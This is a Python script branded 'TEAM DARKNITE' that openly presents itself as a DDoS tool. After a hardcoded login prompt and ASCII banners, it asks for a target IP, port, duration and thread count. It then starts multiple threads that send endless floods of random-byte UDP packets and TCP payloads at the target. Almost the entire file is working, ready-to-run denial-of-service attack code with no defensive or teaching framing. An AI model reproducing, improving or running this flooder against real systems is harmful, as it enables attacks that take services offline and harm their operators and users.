# AUTHOR SAMP NUDOS
import random
import socket
import threading
import os
import time

# ===== BRAND NAME =====
BRAND = "TEAM DARKNITE"
PRINT_TAG = f"[{BRAND}]"

###### MESSAGE MIKA ON TOP! #####
os.system("clear")
os.system("xdg-open https://discord.gg/8gmRVnRRwV")
print("\u001b[36m Welcome to Ddos DARKNITE - " + BRAND)
time.sleep(2)
print("Loading.......")
os.system("clear")

#### Login       
attempts = 0   

while attempts < 100:
    username = input(f'{PRINT_TAG} Enter your username: ')
    password = input(f'{PRINT_TAG} Enter your password: ')

    if username == 'DDOS' and password == 'DDOS':
        print(f'{PRINT_TAG} Login successful — Welcome!')
        break
    else:
        print(f'{PRINT_TAG} Incorrect credentials. Try again.')
        attempts += 1
        continue
os.system("clear")

# ===== ASCII LOGO =====
print(f"""
\u001b[36m
████████╗███████╗ █████╗ ███╗   ███╗    ██████╗  █████╗ ██████╗ ██╗  ██╗███╗   ██╗██╗████████╗███████╗
╚══██╔══╝██╔════╝██╔══██╗████╗ ████║    ██╔══██╗██╔══██╗██╔══██╗██║  ██║████╗  ██║██║╚══██╔══╝██╔════╝
   ██║   █████╗  ███████║██╔████╔██║    ██████╔╝███████║██████╔╝███████║██╔██╗ ██║██║   ██║   █████╗  
   ██║   ██╔══╝  ██╔══██║██║╚██╔╝██║    ██╔═══╝ ██╔══██║██╔══██╗██╔══██║██║╚██╗██║██║   ██║   ██╔══╝  
   ██║   ███████╗██║  ██║██║ ╚═╝ ██║    ██║     ██║  ██║██║  ██║██║  ██║██║ ╚████║██║   ██║   ███████╗
   ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝    ╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝   ╚═╝   ╚══════╝
                                                                                                      
          \u001b[36m >>>>>>>>> Powered by {BRAND} <<<<<<<<<
""")

# ===== BANNER =====
print(f"""
\u001b[36m
\t  AUTHOR TOOLS : SAMP NUDOS
\t  POWERED BY   : {BRAND}
\t╔═╗╔═╗╔╦╗╔═╗   ╔╗╔╦ ╦╔╦╗╔═╗╔═╗
\t╚═╗╠═╣║║║╠═╝───║║║║ ║ ║║║ ║╚═╗
\t╚═╝╩ ╩╩ ╩╩     ╝╚╝╚═╝═╩╝╚═╝╚═╝  V 1.5
""")

# ===== INPUTS =====
ip = str(input(f"{PRINT_TAG} Target IP :"))
port = int(input(f"{PRINT_TAG} Target Port :"))
choice = str(input(f"{PRINT_TAG} (y/n) :"))
times = int(input(f"{PRINT_TAG} Time :"))
threads = int(input(f"{PRINT_TAG} Threads :"))

# ===== METHODS =====
def run():
    data = os.urandom(1024) 
    i = random.choice(("[*]","[!]","[#]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            addr = (str(ip),int(port))
            for x in range(times):
                s.sendto(data,addr)
            print(f"{i} {PRINT_TAG} Attack Sent!!!")
        except:
            print(f"{PRINT_TAG} Error!!!")

def run2():
    data = os.urandom(999)
    i = random.choice(("[*]","[!]","[#]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((ip,port))
            s.send(data)
            for x in range(times):
                s.send(data)
            print(f"{i} {PRINT_TAG} Attack Sent!!!")
        except:
            s.close()
            print(f"{PRINT_TAG} Error!!!")
            
def run3():
    data = os.urandom(818)
    i = random.choice(("[*]","[!]","[#]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((ip,port))
            s.send(data)
            for x in range(times):
                s.send(data)
            print(f"{i} {PRINT_TAG} Attack Sent!!!")
        except:
            s.close()
            print(f"{PRINT_TAG} Error!!!")
            
def run4():
    data = os.urandom(16)
    i = random.choice(("[*]","[!]","[#]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((ip,port))
            s.send(data)
            for x in range(times):
                s.send(data)
            print(f"{i} {PRINT_TAG} Attack Sent!!!")
        except:
            s.close()
            print(f"{PRINT_TAG} Error!!!")
											
# ===== THREADS =====
for y in range(threads):
    if choice == 'y':
        threading.Thread(target=run).start()
        threading.Thread(target=run2).start()
        threading.Thread(target=run3).start()
    else:
        threading.Thread(target=run4).start()
